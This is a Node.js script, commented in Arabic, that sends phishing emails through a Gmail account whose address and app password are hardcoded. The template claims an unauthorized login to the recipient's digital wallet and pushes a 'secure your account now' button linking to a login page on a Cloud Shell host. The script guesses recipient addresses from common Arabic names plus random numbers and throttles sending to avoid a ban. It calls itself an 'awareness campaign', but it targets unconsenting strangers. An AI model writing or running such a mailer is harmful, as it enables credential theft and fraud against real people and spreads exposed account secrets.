const nodemailer = require('nodemailer');

const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: {
        user: 'mradmrad1123112@gmail.com',
        pass: 'lhfy qsdm wrae khdu' 
    }
});

// الرابط المباشر لموقعك التوعوي الذي أرسلته
const MY_SITE_URL = "https://8081-cs-1064216695892-default.cs-europe-west1-haha.cloudshell.dev/login.html"; 

const emailTemplate = `
<div style="direction: rtl; text-align: center; background-color: #000; padding: 40px; font-family: 'Arial', sans-serif; border: 2px solid #D4AF37;">
    <h1 style="color: #D4AF37; font-size: 26px; margin-bottom: 20px;">تنبيه أمني: نظام البطاش الرقمي</h1>
    <div style="background: #111; padding: 25px; border-radius: 10px; border: 1px solid #333; margin: 20px 0;">
        <p style="color: #fff; font-size: 18px; line-height: 1.8;">
            تم رصد عملية دخول غير مصرح بها لمحفظتك الرقمية من جهاز جديد.
            <br>
            لحماية رصيدك من السرقة، يرجى تأمين الحساب عبر الرابط أدناه فوراً.
        </p>
        
        <a href="${MY_SITE_URL}" style="display: inline-block; padding: 16px 45px; background-color: #D4AF37; color: #000; text-decoration: none; font-weight: bold; border-radius: 5px; font-size: 20px; margin-top: 15px; box-shadow: 0 4px 15px rgba(212, 175, 55, 0.4);">
            تأمين الحساب الآن
        </a>
    </div>
    <p style="color: #555; font-size: 12px; margin-top: 20px;">🛡️ مبادرة الوعي السيبراني - مشروع البطاش</p>
</div>
`;

async function startAwarenessCampaign() {
    // قائمة أسماء عربية متنوعة للتخمين
    const names = ["mohammed", "ahmed", "khaled", "ali", "omar", "fatima", "sara", "maryam", "abdullah", "youssef"];
    console.log("🚀 المحرك يعمل الآن... الرابط نشط: " + MY_SITE_URL);

    for (let name of names) {
        // تخمين 20 بريد لكل اسم
        for (let i = 0; i < 20; i++) {
            let targetEmail = `${name}${Math.floor(Math.random() * 9999)}@gmail.com`;

            let mailOptions = {
                from: '"تنبيه أمني - البطاش" <mradmrad1123112@gmail.com>',
                to: targetEmail,
                subject: '🚨 عاجل: نشاط مشبوه في حسابك الرقمي',
                html: emailTemplate
            };

            try {
                await transporter.sendMail(mailOptions);
                console.log(`✅ تم إرسال رسالة التوعية إلى: ${targetEmail}`);
                
                // تأخير 3 ثوانٍ للحفاظ على أمان الحساب من الحظر
                await new Promise(resolve => setTimeout(resolve, 3000)); 
            } catch (error) {
                console.log(`❌ فشل الإرسال لـ: ${targetEmail} (تأكد من تشغيل الجلسة)`);
            }
        }
    }
    console.log("🏁 المهمة اكتملت!");
}

startAwarenessCampaign();
